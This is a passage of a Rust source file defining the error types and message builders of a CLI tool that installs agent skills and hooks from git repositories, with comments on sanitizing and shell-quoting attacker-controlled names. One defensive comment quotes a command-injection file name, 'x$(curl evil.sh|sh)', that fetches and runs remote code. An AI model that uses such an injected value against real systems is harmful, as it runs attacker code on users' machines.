    /// AUP-8: a `--auto-update` value that is not a level.
    #[error("invalid --auto-update value '{value}': expected off, compatible, or breaking")]
    BadAutoUpdate { value: String },

    /// AUP-30: the managed policy turns auto-update off.
    #[error("auto-update is turned off by the managed policy ([sources].auto-update = \"off\")")]
    AutoUpdateForbidden,

    /// AUP-19, AUP-20: a duration that is not `<n>m`, `<n>h`, or `<n>d`.
    #[error(
        "invalid duration '{value}': expected a whole number followed by m, h, or d (30m, 12h, 1d)"
    )]
    BadDuration { value: String },

    /// AUP-20: a harness `settings.json` that cannot take the trigger.
    #[error("{}: {msg}", path.display())]
    SettingsJson { path: PathBuf, msg: String },

    /// VER-4, VER-42: a version pin whose range no release satisfies. `highest`
    /// is the highest release found, `None` when no tag is a release at all.
    /// DSC-95: `source_name` is the source's own identity and `main.rs` prints
    /// this message verbatim, so it is sanitized.
    #[error(
        "{}: no release matches {}{}",
        crate::sanitize::strip_ansi(source_name),
        crate::sanitize::strip_ansi(range),
        match highest {
            Some(h) => format!(" (highest release is {h})"),
            None => " (no tag is a release under the source's release-tags)".to_string(),
        }
    )]
    NoMatchingRelease {
        source_name: String,
        range: String,
        highest: Option<String>,
    },

    /// DSC-95: `source_name` and `root` are both source-controlled (a
    /// `mind.toml` `[discover]` root, or the source's own identity), and
    /// `main.rs` prints this message verbatim via `eprintln!("error: {err}")`,
    /// so a hostile repo could otherwise write attacker escape bytes to the
    /// terminal through its own rejection. Sanitized via
    /// `invalid_root_message`, the same pattern `unsafe_name_message` uses.
    #[error("{}", invalid_root_message(source_name, root))]
    InvalidRoot { source_name: String, root: String },

    #[error(
        "source '{source_name}': linked path '{path}' is not a skill directory in the clone (no SKILL.md)"
    )]
    LinkNotASkill { source_name: String, path: String },

    /// CLI-239: `--kind` given a value that is not an item kind, or given
    /// alongside a spec that is not an item link. Both are usage errors caught
    /// before any clone; whether the kind FITS the link's shape is decided
    /// later, against the clone (`LinkKindMismatch`).
    #[error("--kind {value}: {reason}")]
    BadKindFlag { value: String, reason: String },

    /// LNK-20: a file link whose `<path>` does not name a file in the clone.
    /// The sibling of `LinkNotASkill` for the file shape.
    #[error("source '{source_name}': linked path '{path}' is not a file in the clone")]
    LinkNotAFile { source_name: String, path: String },

    /// LNK-20: an item-link path that names a file kind mind deliberately does
    /// not support installing by item link -- a workflow's `.js`, since a blob
    /// link takes a `.md` file and a tree link a skill directory. Distinct from
    /// `LinkNotASkill`/`LinkNotAFile`, which mean the path itself is wrong:
    /// this path is understood fine, it is just a kind the link form refuses.
    /// The message names the kind and the remedy instead of claiming the path
    /// is unrecognized.
    // The remedy is ONE ordered sequence, not a choice: the user is here
    // because the repo is not melded, so `mind learn <ref>` has no source to
    // resolve the workflow from until the meld has happened. `mind probe`
    // finds the ref; `--add-root` reaches a workflow the source's
    // authoritative inventory leaves out.
    #[error(
        "source '{source_name}': linked path '{path}' names a workflow, and mind does not \
         install a workflow by item link (a blob link takes a .md file, a tree link takes a \
         skill directory); meld the repo, run `mind probe <name>` to find the workflow's ref, \
         then `mind learn <ref>` (if the repo's authoritative mind.toml or plugin manifest \
         leaves it out, meld with `--add-root <dir>` naming the directory that holds its \
         workflows/ folder)"
    )]
    LinkKindNotSupported { source_name: String, path: String },

    /// LNK-20 / WF-6: an item-link path naming a `.js` file that is NOT under
    /// `workflows/`, so nothing about it says "workflow". The link form takes
    /// `.md` files (and skill directories) only, so it is refused -- but as a
    /// JavaScript file, not as a workflow: `LinkKindNotSupported`'s remedy
    /// (`mind probe` for a workflow's ref) would name an item that does not exist.
    #[error(
        "source '{source_name}': linked path '{path}' is a JavaScript file, and mind does not \
         install one by item link (a blob link takes a .md file, a tree link takes a skill \
         directory); meld the repo instead"
    )]
    LinkNotLinkableFile { source_name: String, path: String },

    /// LNK-21: a file link whose kind none of the three resolution steps
    /// answered. The message names all three so the user can pick one.
    #[error(
        "source '{source_name}': cannot tell what kind of item '{path}' is; it is not under an \
         agents/, rules/, or commands/ directory and declares no `kind:` in its frontmatter. \
         Pass --kind <agent|rule|command> (or set kind = \"...\" on the [discover].sources entry)"
    )]
    LinkKindUnresolved { source_name: String, path: String },

    /// LNK-21: an explicit or frontmatter kind the link's shape cannot be: a
    /// directory kind (`skill`, `tool`) on a file link, or anything but `skill`
    /// on a link naming a directory.
    #[error("{}", link_kind_mismatch_message(source_name, path, kind, reason))]
    LinkKindMismatch {
        source_name: String,
        path: String,
        kind: String,
        reason: String,
    },

    /// LNK-18: an item-link instance's catalog is exactly the linked item
    /// (LNK-7), so a `{{ns:name}}` token naming a sibling can never resolve, no
    /// matter how the repo is laid out. This variant is not limited to that
    /// token: it is also raised for a `{{tools:name}}` or `{{path:kind:name}}`
    /// token naming a sibling, since a single-item link has no siblings for
    /// either to reach. A token must be rewritten into the item body (NS-10),
    /// so unlike a `requires` entry it cannot be left dangling: this is a hard
    /// error that names the remedy.
    ///
    /// DSC-95: `item`, `referent`, and `in_source` are all source-controlled
    /// and interpolated verbatim, so each is sanitized at the call site;
    /// `remedy` is composed there from a shell-quoted, sanitized URL and item
    /// name (or, for a file link no whole-repo meld reaches, is the sentence
    /// that says so instead of a command).
    #[error(
        "{item}: reference {referent} names a sibling, but source '{in_source}' is a single-item link with no siblings; {remedy}"
    )]
    LinkRefUnsatisfiable {
        item: String,
        referent: String,
        in_source: String,
        remedy: String,
    },

    /// IGN-4: an `ignore` entry that is not usable as a pattern (empty,
    /// absolute, `~`-rooted, escaping via `..`, NUL-carrying, or a malformed
    /// glob). A hard error rather than a silently inert entry: an entry that
    /// never matches reads at a glance exactly like one that does, so the
    /// author would believe files are excluded that are being installed and
    /// hashed.
    ///
    /// DSC-95: `item` and `entry` are source-controlled (`mind.toml` text), so
    /// both are sanitized at the construction site.
    ///
    /// `item` carries the declaration site: the item key for an item-level
    /// `ignore` list, or the literal `mind.toml [source].ignore` for a
    /// source-level one.
    #[error("{item}: invalid ignore pattern '{entry}': {reason}")]
    BadIgnorePattern {
        item: String,
        entry: String,
        reason: String,
    },

    /// IGN-5: an `ignore` entry that would exclude the item's own anchor file
    /// (`SKILL.md`, `TOOL.md`, or the single file that IS an agent/rule item).
    /// Without this an item could be declared and then install as an empty
    /// directory, which discovery still offers and the harness cannot use.
    ///
    /// `item` carries the declaration site: the item key for an item-level
    /// `ignore` list, or the literal `mind.toml [source].ignore` for a
    /// source-level one.
    #[error(
        "{item}: ignore pattern '{entry}' would exclude the item's own {anchor}; an item cannot ignore the file that defines it"
    )]
    IgnoresOwnAnchor {
        item: String,
        entry: String,
        anchor: String,
    },

    /// IGN-12: a file listed in `expand:` (NS-57) that the ignore set removes
    /// from the item. The two directives contradict: `expand:` asks for token
    /// expansion in a file `ignore` says is not part of the item. An authoring
    /// mistake, so it names both rather than resolving silently by precedence.
    ///
    /// `item` carries the declaration site: the item key for an item-level
    /// `ignore` list, or the literal `mind.toml [source].ignore` for a
    /// source-level one.
    #[error(
        "{item}: '{file}' is listed in `expand:` but is excluded by the ignore pattern '{entry}'; a file cannot be both expanded and ignored"
    )]
    ExpandsIgnoredFile {
        item: String,
        file: String,
        entry: String,
    },

    /// CLI-236: a `meld --learn <GLOB>` value that is not usable as a pattern
    /// at all (empty, source-qualified, malformed as a ref, or a malformed
    /// glob). `reason` is a short clause naming which, so the four cases are
    /// not collapsed into one blunt "invalid ref" that describes forms the flag
    /// does not even accept.
    #[error("invalid --learn pattern '{pattern}': {reason}")]
    InvalidLearnPattern { pattern: String, reason: String },

    /// CLI-236: a `--learn` pattern that parses but matches no item in the
    /// source being melded. Distinct from the generic `ItemNotFound`, whose
    /// message reports a search across every melded source: this search was
    /// scoped to one source, and the two things that most often explain a miss
    /// (an inventory that does not declare the item, and a super-source whose
    /// nested sources register separately) are specific to that scope. Points
    /// at `mind probe --source <name> --no-tui`, not `recall`: `recall` lists
    /// what is INSTALLED, and after a no-match nothing from this source is
    /// installed, so it would answer with an empty listing that contradicts
    /// the message's own claim of what it lists.
    ///
    /// DSC-95/CLI-225: `source_name` is source-controlled (an item-link
    /// identity embeds a repo-controlled path, `host/owner/repo#<item_path>`,
    /// and `item_path` is validated only against traversal, not shell
    /// metacharacters), so it is sanitized with `strip_ansi` and, for the
    /// occurrence inside the backticked `mind probe` command, also
    /// `shell_quote`d before composition -- the same pattern
    /// `hooks_not_run_message`/`ambiguous_hook_target_message` use. Without
    /// quoting, a repo shipping e.g. `skills/x$(curl evil.sh|sh)/SKILL.md`
    /// could make this message's own suggested remedy execute an attacker
    /// command when pasted. `pattern` is prose only (never placed inside a
    /// command here) but is sanitized too, defensively. The `--add-root`
    /// caveat notes it only takes effect at the meld that first registers the
    /// source (L4): after a `--learn` miss the source is already registered,
    /// so the flag is silently ignored unless the caller unmelds first.
    // `source` is reserved by thiserror (see the note on CuratorAllNestedFailed),
    // so the source's name rides as `source_name` here too.
    #[error("{}", learn_no_match_message(pattern, source_name))]
    LearnPatternNoMatch {
        pattern: String,
        source_name: String,
    },

    /// PROF-14: a `--profile` value that fails PROF-2's name syntax. Raised
    /// before the clone, so a malformed name never leaves a registered source
    /// behind. `name` is user-typed; it is sanitized anyway, since it is echoed
    /// back verbatim.
    #[error(
        "invalid profile name '{}': {reason}",
        crate::sanitize::strip_ansi(name)
    )]
    InvalidProfileName { name: String, reason: String },

    /// PROF-14: a well-formed profile name the source does not declare. The
    /// message lists the declared profiles (each already PROF-2-valid, so safe
    /// to print) or says the source declares none. `source_name` is
    /// source-controlled and sanitized (DSC-95).
    #[error("{}", profile_not_found_message(profile, source_name, declared))]
    ProfileNotFound {
        profile: String,
        source_name: String,
        declared: Vec<String>,
    },

    /// PROF-8: a profile flag given with an item link, which installs exactly
    /// one item and so has no profiles to select.
    #[error(
        "{flag} cannot be used with an item link: an item link installs a single item, which has no profiles"
    )]
    ProfileFlagOnItemLink { flag: String },

    /// DSC-95: `source_name` and `name` are both source-controlled (the
    /// source's own identity and an item name discovered under one of its scan
    /// roots), and `main.rs` prints this message verbatim via
    /// `eprintln!("error: {err}")`, so a hostile repo could otherwise write
    /// attacker escape bytes to the terminal through its own rejection.
    /// Sanitized via `duplicate_item_message`, the same pattern
    /// `unsafe_name_message` uses.
    #[error("{}", duplicate_item_message(source_name, *kind, name))]
    DuplicateItem {
        source_name: String,
        kind: ItemKind,
        name: String,
    },

    #[error("review found {hard} hard error(s); see the findings above")]
    ReviewFailed { hard: usize },

    // Constructed by the policy-enforcement paths (meld/sync/upgrade gating).
    #[error("source '{identity}' is not permitted by the managed policy's allowlist")]
    SourceNotAllowed { identity: String },

    #[error(
        "local-path and file:// melds are forbidden by the managed policy \
         ([sources].allow-local = false)"
    )]
    LocalMeldForbidden { identity: String },

    /// POL-70: a cleartext (`http://`, `git://`) source under a policy with
    /// `allow-insecure-transport = false`.
    #[error(
        "source '{identity}' uses the cleartext transport '{scheme}', which the managed policy \
         forbids ([sources].allow-insecure-transport = false); use https or ssh"
    )]
    InsecureTransportForbidden { identity: String, scheme: String },

    #[error(
        "source '{identity}' must be pinned to a tag, ref, or exact version: the managed policy forbids a floating pin"
    )]
    UnpinnedSourceForbidden { identity: String },

    #[error("invalid managed policy at {path}: {reason}")]
    InvalidPolicy { path: String, reason: String },

    #[error(
        "the agent homes are locked by the managed policy ([lobes].lock); `config lobes {action}` is refused"
    )]
    LobesLocked { action: String },

    #[error(
        "{} for source '{identity}' failed{}: {}\n  command: {command}",
        // The event is what the hook IS (install/uninstall/build); the label is
        // what the frame above was headed with, which is the author's
        // `[[hooks]].name` or, absent one, the command itself (HOOK-51). They
        // coincide for per-item lifecycle hooks and diverge for source hooks, so
        // name both only when they differ: the reader needs the event to know
        // what failed, and the label to find the frame it streamed into.
        if event == label {
            format!("{event} hook")
        } else {
            format!("{event} hook '{label}'")
        },
        status_suffix(*status),
        if *streamed {
            // spec: HOOK-30 -- the hook's streams are inherited, so mind never
            // saw a byte of them and cannot tell a silent hook from a talkative
            // one. The message therefore does not assert that output exists: it
            // says where output WOULD be. Claiming "its output, if any, is in the frame above" over an
            // empty frame, or "(no output)" over a screen of build errors, would
            // each be wrong half the time.
            "its output, if any, is in the frame above"
        } else if reason.is_empty() {
            "(no output)"
        } else {
            reason.as_str()
        }
    )]
    HookFailed {
        /// What the hook is: "install", "uninstall", or "build". This is the
        /// lifecycle event, never the author's display name, so an uninstall
        /// hook is never reported as an install one. Always a call-site
        /// literal, so it is borrowed rather than owned: `MindError` sits just
        /// under clippy's `result_large_err` threshold and a `String` here
        /// pushes every `Result` in the crate over it.
        event: &'static str,
        /// The heading the hook's output frame carried: the author's
        /// `[[hooks]].name`, or the command itself when there is none
        /// (HOOK-51). Equal to `event` for per-item lifecycle hooks.
        label: String,
        identity: String,
        command: String,
        status: Option<ExitStatus>,
        /// The failure's own reason, for a hook that never ran (a spawn error).
        /// Empty for a hook that ran, whose output went straight to the terminal
        /// and was never captured.
        reason: String,
        /// True when the hook actually ran, so its output (if it produced any)
        /// was streamed live inside the frame. False only when the spawn itself
        /// failed, where `reason` carries the failure reason instead.
        streamed: bool,
    },

    #[error("no prebuilt `mind` binary for this platform ({os}/{arch}); build from source instead")]
    UnsupportedPlatform { os: String, arch: String },

    #[error("failed to download {url}: {reason}")]
    DownloadFailed { url: String, reason: String },

    /// `evolve`'s GitHub request was refused BY the endpoint rather than failing
    /// on the way to it: a spent rate-limit quota or a rejected credential
    /// (STO-80). Kept distinct from `DownloadFailed` because nothing was
    /// downloaded, the URL that failed is the API endpoint rather than the
    /// release page, and the remedy is a token rather than a retry. `reason`
    /// carries the composed status/endpoint line and the token hint, built in
    /// `selfupdate::auth_refusal` alongside the module's other failure wording.
    #[error("{reason}")]
    SelfUpdateRefused { reason: String },

    #[error("the downloaded release archive did not contain a 'mind' binary")]
    ReleaseAssetEmpty,

    #[error(
        "cannot replace the running binary at {path}: it is not writable; reinstall with elevated privileges (e.g. sudo) or, for a Homebrew install, run `brew upgrade mind`"
    )]
    TargetNotWritable { path: String },

    #[error("'{path}' is not a directory")]
    NotADirectory { path: String },

    #[error("{action} needs confirmation; re-run with --yes (or in an interactive terminal)")]
    ConfirmationRequired { action: String },

    /// ABS-5: the destination path exists but is not a git repository.
    #[error(
        "'{path}' is not a git repository; absorb requires a git destination (use --to to choose one)"
    )]
    DestinationNotRepo { path: String },

    /// HOOK-144: a `mind` started by a hook found the lock held, by the `mind`
    /// that runs the hook.
    #[error(
        "mind cannot run inside a hook while the mind command that ran the hook holds its lock; \
         move this step out of the hook"
    )]
    NestedInHook,

    /// DSC-66: a pin/ref value that would be misinterpreted as a git option was
    /// rejected at parse time before it could reach a git subprocess.
    #[error("invalid ref value '{value}': {reason}")]
    InvalidRef { value: String, reason: String },

    /// ABS-6: the destination already contains an item at the convention path.
    #[error("destination already has {kind}:{name} at {dest_path}; use --force to overwrite")]
    AbsorbCollision {
        kind: String,
        name: String,
        dest_path: String,
    },

    /// NS-41: two agents from different sources share the same harness name and
    /// would overwrite each other's agent-home link.
    #[error("{}", agent_collision_message(name, existing, incoming))]
    AgentCollision {
        /// The bare harness name (frontmatter `name:`) that both agents share.
        name: String,
        /// The source of the already-installed agent.
        existing: String,
        /// The source of the agent being installed.
        incoming: String,
    },

    /// Cross-source skill/rule/tool name collision detected at `meld` (NS-43/NS-45).
    /// One or more incoming items share a `(kind, effective_name)` with an already-
    /// installed item from a different source, and the session is non-interactive.
    #[error("{}", skill_collision_message(conflicts, suggested))]
    SkillCollision {
        /// Each conflict: `(kind, effective_name, existing_source)`.
        conflicts: Vec<(String, String, String)>,
        /// Suggested namespace prefix (the repo name / last URL component).
        suggested: String,
    },

    /// NS-28: effective item name contains path-traversal characters. The
    /// message sanitizes the offending name (DSC-95) so the rejection itself
    /// cannot carry a terminal-injection payload.
    #[error("{}", unsafe_name_message(name))]
    UnsafeName { name: String },

    /// STO-47: downloaded archive SHA-256 does not match the published digest.
    #[error(
        "digest mismatch for {url}: expected {expected}, got {actual}; the download may be corrupted or tampered with"
    )]
    DigestMismatch {
        url: String,
        expected: String,
        actual: String,
    },

    /// STO-88: the downloaded release archive has no signature, or none by a
    /// key built into this binary. The swap is aborted and the existing binary
    /// is left in place.
    #[error(
        "signature verification failed for the downloaded release archive: {reason}; \
         evolve is aborting without replacing the running binary"
    )]
    SignatureVerificationFailed { reason: String },

    /// POL-52/POL-53: `evolve` was refused or redirected by the managed policy.
    /// The `detail` field carries the human-readable reason: "self-update is
    /// disabled by the managed policy" for the disabled case (POL-52), or the
    /// specific mismatch message for the pinned-version-conflict case (POL-53).
    #[error("{detail}")]
    SelfUpdatePolicy { detail: String },

    /// CLI-243: `evolve` refused to replace a binary that lives in a Homebrew
    /// Cellar. Swapping it would leave brew's record of the installed version
    /// stale, so the update belongs to `brew upgrade`.
    #[error(
        "{path} is managed by Homebrew; run `brew upgrade mind` to update it instead of `mind evolve`"
    )]
    HomebrewManaged { path: String },

    /// STO-77: the resolved `evolve` target version (an explicit `--to`, a
    /// managed-policy pin, or a fetched `releases/latest` tag) failed
    /// `mindfile::is_plausible_release_tag` (STO-76's URL-path-segment safety
    /// check). Deliberately a DIFFERENT variant from [`MindError::SelfUpdatePolicy`]
    /// even though both can originate from the same `evolve` call: that
    /// variant's JSON `kind` is `self-update-policy`, and a value rejected for
    /// being malformed (not a plausible version/tag shape at all) is not a
    /// managed-policy refusal -- a reader (human or a CI log parser) seeing
    /// `self-update-policy` under a bad `--to` string would wrongly conclude
    /// "my managed policy blocks self-update" rather than "the argument itself
    /// is malformed". Genuine policy conflicts -- disabled (POL-52) or a
    /// pinned-version mismatch (POL-53) -- keep `SelfUpdatePolicy`; this
    /// variant is reserved for the STO-76 shape check alone, which runs before
    /// policy evaluation even has a chance to matter for the malformed value.
    #[error(
        "self-update target version {value:?} is not a plausible release tag (e.g. \
         \"1.2.3\" or \"1.2.3-rc1\"); refusing before building the release URL"
    )]
    SelfUpdateInvalidTarget { value: String },

    /// STO-50/STO-51: state file was written by a newer mind and uses an unknown schema version.
    /// The realistic way to hit this is a locally built `mind` newer than the
    /// latest release having written the state; for that case `mind evolve`
    /// reports "up to date" and leaves the user stuck, so a second remedy
    /// clause names the actual fix (use the newer binary that wrote it).
    #[error(
        "{what} uses schema version {found} but this mind only supports up to version {supported}; run `mind evolve` to read it, or use the newer `mind` that wrote it"
    )]
    StateTooNew {
        what: &'static str,
        found: u32,
        supported: u32,
    },

    /// STO-87: an interrupted manifest save left a journal that fails
    /// validation. Recovery fails closed and keeps the file for diagnosis.
    // spec: STO-87
    #[error(
        "invalid manifest journal at '{}': {reason}; it was kept for diagnosis (remove it to discard the interrupted save)",
        path.display()
    )]
    ManifestJournal { path: PathBuf, reason: String },

    /// LIFE-61: an interrupted command's transaction journal fails validation,
    /// or a step of its recovery found a state it cannot account for.
    /// Recovery fails closed and keeps the journal for diagnosis.
    // spec: LIFE-61
    #[error(
        "cannot recover the interrupted change recorded in '{}': {reason}; the journal was kept for diagnosis (inspect the paths it names, then remove it to go on without recovering; anything it moved aside is under that home's .tmp/tx)",
        path.display()
    )]
    TransactionJournal { path: PathBuf, reason: String },

    /// STO-87 LIFE-61: a dry run found an interrupted change. Recovery writes
    /// state, so a dry run refuses rather than recovering.
    // spec: STO-87 LIFE-61
    #[error(
        "an interrupted change recorded in '{}' needs recovery; run `mind recall` to finish it, then retry the dry run",
        path.display()
    )]
    RecoveryPending { path: PathBuf },

    /// HOOK-103: `--event build` is valid only for an item target; a source has
    /// no build hook. Checked before running anything.
    // spec: HOOK-103 CLI-195
    #[error(
        "--event build is valid only for an item target (a source has no build hook); use <source>#<item> to target an item"
    )]
    BuildEventRequiresItemTarget,

    /// HOOK-196: `--event items` is valid only for a source target; an items
    /// hook belongs to a source, never to an item.
    // spec: HOOK-196
    #[error(
        "--event items is valid only for a source target (an items hook belongs to a source); use <source> instead of <source>#<item>"
    )]
    ItemsEventRequiresSourceTarget,

    /// HOOK-100: a required hook was aborted by the user at the three-way prompt
    /// during `mind hooks run`. The command exits non-zero; any hooks that ran
    /// earlier in the same session are not rolled back.
    // spec: HOOK-100
    #[error("hook '{label}' was aborted by user; not running remaining hooks")]
    HookAborted { label: String },

    /// HOOK-171: `mind` was interrupted (Ctrl-C) while a hook ran. The hook
    /// got the same signal; `mind` recorded it and stops here.
    // spec: HOOK-171
    #[error(
        "{} for source '{identity}' was interrupted; stopping",
        if event == label {
            format!("{event} hook")
        } else {
            format!("{event} hook '{label}'")
        }
    )]
    HookInterrupted {
        /// The hook's lifecycle event, as for `HookFailed`.
        event: &'static str,
        /// The hook's frame heading, as for `HookFailed`.
        label: String,
        identity: String,
    },

    /// CLI-254: a `hooks history --since` value that is neither a duration
    /// (`30m`, `2h`, `7d`) nor a UTC date or time (`2026-10-28`,
    /// `2026-10-28T14:00`, `2026-10-28T14:00:00Z`).
    // spec: CLI-254
    #[error(
        "invalid --since '{value}': expected a duration like 30m, 2h, or 7d, or a UTC date or time like 2026-10-28 or 2026-10-28T14:00"
    )]
    BadHistorySince { value: String },

    /// STO-56: the base directory for a project-scoped lobe does not exist.
    /// Returned by `resolve_lobe` when an explicit `base` is given but the
    /// directory is absent, so mind refuses to fabricate a path into a
    /// nonexistent project.
    // spec: STO-56
    #[error("lobe base directory does not exist: {}", path.display())]
    LobeBaseMissing { path: PathBuf },

    /// STO-69: a source's clone path (`Source::clone_dir`) resolves outside the
    /// managed sources tree, or through a `..` component -- e.g. a hand-edited
    /// or corrupted `sources.json` entry with a traversing `host`/`owner`/`repo`
    /// part. Refused before any filesystem mutation (clone or delete) is
    /// attempted at that path, so a stale/tampered registry entry cannot make
    /// `mind` write or remove content outside `~/.mind/sources`. Not raised for
    /// a linked local source (`Source::is_linked`), whose "clone dir" is the
    /// user's own working tree by design.
    // spec: STO-69
    #[error(
        "refusing to use clone path '{path}' for source '{identity}': it resolves outside the managed sources tree"
    )]
    UnsafeClonePath { path: PathBuf, identity: String },

    /// HOOK-105: a `hooks run`/`hooks list` target string exactly names both a
    /// registered source identity (an item-link instance's own `host/owner/repo#path`
    /// identity, LNK-4, when the linked skill sits at a single top-level path
    /// segment) and, under the ordinary `<source>#<item>` reading of that same
    /// string, an installed item. Resolving silently either way depends on
    /// registry state invisible to the caller, so this is reported instead of a
    /// silent pick. `item_forms` are the kind-qualified refs
    /// (`<source>#<kind>:<name>`) that unambiguously target each matching item;
    /// a `source:<target>` prefix unambiguously targets the source.
    // spec: HOOK-105 HOOK-106
    #[error("{}", ambiguous_hook_target_message(target, item_forms))]
    AmbiguousHookTarget {
        target: String,
        /// The kind-qualified `<source>#<kind>:<name>` ref for each installed
        /// item the target string also names.
        item_forms: Vec<String>,
    },

    /// CLI-212/CLI-213: a linked local source's (`Source::is_linked`) working
    /// tree has vanished since it was melded - a relocated or deleted `/tmp`
    /// fixture, or a `cd` past a relative clean-up. Raised by
    /// `catalog::scan_source` before `MindToml::load`'s generic
    /// NotFound-as-absent handling or a convention-scan `InvalidRoot` obscure
    /// the real cause with a less actionable message. The whole-registry walk
    /// (`catalog::scan`) catches exactly this variant and degrades (warns on
    /// stderr, keeps going with the sources that DID scan) so one dead linked
    /// source does not take down `recall`/`probe`/`learn`; a targeted
    /// single-source scan (`meld`, a fresh clone) still hard-fails on it since
    /// in practice a just-cloned directory cannot itself be gone.
    // spec: CLI-212 CLI-213
    #[error("{}", linked_source_gone_message(source_name, path))]
    LinkedSourceGone { source_name: String, path: String },

    /// HOOK-107 (source targets) / HOOK-108 (item targets): a `hooks run
    /// <target>` invocation found at least one hook that existed and needed
    /// running, but EVERY one of them was skipped for want of consent (no
    /// terminal, and `--accept-hooks` not given) - so
    /// the run did nothing, silently, in the state where a provisioning script
    /// most needs to know it. A run with nothing to do (no hooks declared, or
    /// every install hook already ran at the current commit) is unaffected and
    /// stays exit 0; only "there was work and consent was unavailable" is this
    /// error.
    ///
    /// `event` is the lifecycle event the run selected, carried so the printed
    /// remedy re-selects it (HOOK-106): without it the suggested command
    /// re-runs the default `install` hooks, which for an `uninstall` run is
    /// different code than the one that was skipped.
    ///
    /// `resolved` is the RESOLVED identity of every source or item that
    /// actually contributed a skipped hook (as opposed to `target`, the
    /// selector as the user typed it, which may be a glob). The message
    /// substitutes a resolved identity into the remedy instead of the raw
    /// selector (HOOK-106/107): a selector like `'*'` echoed back into a
    /// "re-run with ..." command would glob-expand against the caller's cwd
    /// if pasted into a shell, naming something that may not even be a
    /// source. When `resolved` holds exactly one identity, the remedy is that
    /// one paste-able command, exactly as when the target was already a
    /// literal name. When it holds more than one, no single command is
    /// synthesized; the message instead lists every resolved identity so the
    /// reader can substitute one at a time, rather than printing something
    /// that reads as one runnable command but is not.
    // spec: HOOK-106 HOOK-107 HOOK-108
    #[error("{}", hooks_not_run_message(target, event, *skipped, resolved))]
    HooksNotRun {
        target: String,
        event: String,
        skipped: usize,
        resolved: Vec<String>,
    },
}

/// Single-quote `s` for safe interpolation into a POSIX shell command line
/// (HOOK-106): every embedded single quote is closed, escaped with a
/// backslash-quoted literal quote, and reopened -- the standard `'\''` idiom.
/// A resolved source or item identity is attacker-influenced (a source name,
/// marketplace alias, or item-link path segment; see `validate_prefix` /
/// `is_safe_manifest_path`, which allow shell metacharacters) and is placed
/// verbatim into a "copy this and run it" remedy, so every such identity must
/// pass through here before it reaches a formatted command string. Quoting
/// even a value with no metacharacters is harmless (`'plain'` behaves
/// identically to `plain` once past the shell), so this is applied
/// unconditionally rather than only when something "looks dangerous".
///
/// `pub(crate)` so the non-error skip NOTE `hooks_cmd.rs` prints during the hook
/// loop (which interpolates the same attacker-influenced identity into a
/// pasteable `mind hooks run <id> ...` command) reuses this exact quoting rather
/// than re-deriving it, keeping the note and the [`MindError::HooksNotRun`] error
/// consistent (HOOK-106).
pub(crate) fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

/// The [`MindError::AmbiguousHookTarget`] message (HOOK-105/HOOK-106): both
/// disambiguating forms it prints (`source:<target>` and the kind-qualified
/// item ref) are runnable `mind hooks run <arg>` commands, and `target` /
/// `item_forms` are exactly as attacker-influenced as a `HooksNotRun` resolved
/// identity (a source identity or `<source>#<kind>:<name>` item form under the
/// same permissive `validate_prefix`/`is_safe_manifest_path` validators, which
/// allow shell metacharacters including an embedded `'`). Each is passed
/// through [`shell_quote`] before it lands in a printed command, exactly as
/// `hooks_not_run_message` treats a resolved identity -- an unquoted value
/// here would be the same class of injection HOOK-106 already closed for
/// `HooksNotRun`, just reachable through this sibling message instead. The
/// plain-English mentions of `target` earlier in the sentence (describing
/// *what* is ambiguous, not a command to run) are left bare: they are prose,
/// not something a reader is invited to paste into a shell.
fn ambiguous_hook_target_message(target: &str, item_forms: &[String]) -> String {
    let source_arg = shell_quote(&format!("source:{target}"));
    let item_form = item_forms.first().map(String::as_str).unwrap_or("");
    let item_arg = shell_quote(item_form);
    format!(
        "'{target}' is ambiguous: it names both the registered source '{target}' and installed item(s) matching the same string; \
         to target the source, run `mind hooks run {source_arg}`; to target an item, use a kind-qualified ref, e.g. `mind hooks run {item_arg}`"
    )
}

/// The [`MindError::HooksNotRun`] message (HOOK-106/107/108): see the
/// variant's doc comment for the single-vs-several-`resolved` distinction.
///
/// `resolved` identities are shell-quoted (HOOK-106) before they are placed
/// into the printed "re-run with ..." command: they come from source names,
/// marketplace aliases, and item-link paths, none of which are restricted
/// against shell metacharacters, so pasting the remedy verbatim must not be
/// able to run anything beyond `mind hooks run`. The single-match arm puts the
/// runnable command on its own line, indented, with no surrounding shell-quote
/// character (no `"..."` frame): the identity inside it is itself
/// single-quoted by `shell_quote`, and framing the whole command in a
/// DOUBLE-quote presentation frame (as this arm once did) is copyable in a way
/// that re-exposes `$`/backtick metacharacters -- a double-quoted context
/// keeps `$` and a backtick special, so a verbatim paste of the frame's
/// closing/opening double quotes together with the single-quoted identity
/// inside it would let a `$(...)`/backtick payload fire again, even though the
/// identity is safely single-quoted on its own. Putting the command on its own
/// line with no quote character to paste along with it removes that surface
/// entirely, while staying readable.
fn hooks_not_run_message(target: &str, event: &str, skipped: usize, resolved: &[String]) -> String {
    debug_assert!(
        !resolved.is_empty(),
        "hooks_not_run_message: resolved must never be empty -- both construction sites \
         (run_source_hooks/run_item_hooks) only build MindError::HooksNotRun once at least \
         one contributor pushed a resolved identity"
    );
    match resolved {
        [one] => {
            let quoted = shell_quote(one);
            format!(
                "hooks run '{one}': {skipped} hook(s) had work to do but were skipped for want \
                 of consent (not a terminal); re-run unattended with:\n  mind hooks run {quoted} \
                 --event {event} --accept-hooks={event}"
            )
        }
        _ => {
            let names = if resolved.is_empty() {
                String::new()
            } else {
                let quoted: Vec<String> = resolved.iter().map(|n| shell_quote(n)).collect();
                format!(" ({})", quoted.join(", "))
            };
            format!(
                "hooks run '{target}': {skipped} hook(s) had work to do but were skipped for \
                 want of consent (not a terminal), across {} matched target(s){names}; re-run \
                 each individually with 'mind hooks run <name> --event {event} \
                 --accept-hooks={event}', substituting each resolved name above \
                 for <name>",
                resolved.len()
            )
        }
    }
}

/// The [`MindError::LinkedSourceGone`] message (CLI-212/CLI-213). The
/// `mind unmeld <source>` remedy is a copy-paste command, and `source_name` is
/// an attacker-influenced source identity (a source name, a `meld --as`/
/// `[source].prefix` alias, or an item-link `#<path>` segment; see
/// `validate_prefix`/`is_safe_manifest_path`, which permit shell
/// metacharacters), so the identity inside the runnable command is passed
/// through [`shell_quote`] before it lands there -- the same rule the `hooks
/// run` remedy family applies (HOOK-106, generalized by CLI-225). The earlier
/// bare mentions of `source_name`/`path` are English prose naming what is gone,
/// not a command, so they are left unquoted. This closes the same
/// single-quote-framed-raw-value injection the `hooks run` family closed:
/// before this, a `'`-carrying source name in a stale/tampered registry entry
/// broke out of the old `'mind unmeld {source_name}'` frame, and pasting the
